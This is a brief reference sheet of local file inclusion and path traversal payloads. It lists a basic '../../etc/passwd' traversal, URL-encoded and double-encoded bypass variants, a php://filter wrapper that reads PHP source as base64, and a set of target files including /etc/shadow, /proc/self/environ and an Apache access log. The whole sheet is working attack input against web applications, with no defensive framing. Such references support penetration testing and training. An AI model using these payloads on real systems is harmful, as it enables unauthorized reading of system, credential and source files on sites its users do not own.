# LFI / Path Traversal Reference
Tags: LFI, local file inclusion, path traversal, directory traversal, php wrapper, file read

## Basic
- `?page=../../etc/passwd`

## Encoding Bypasses
- URL encode: `?page=%2e%2e/%2e%2e/etc/passwd`
- Double encode: `?page=%252e%252e%252fetc%252fpasswd`

## PHP Wrappers
- `?page=php://filter/convert.base64-encode/resource=index.php`

## Target Files
- `/etc/passwd`, `/etc/shadow`, `/proc/self/environ`, `/var/log/apache2/access.log`
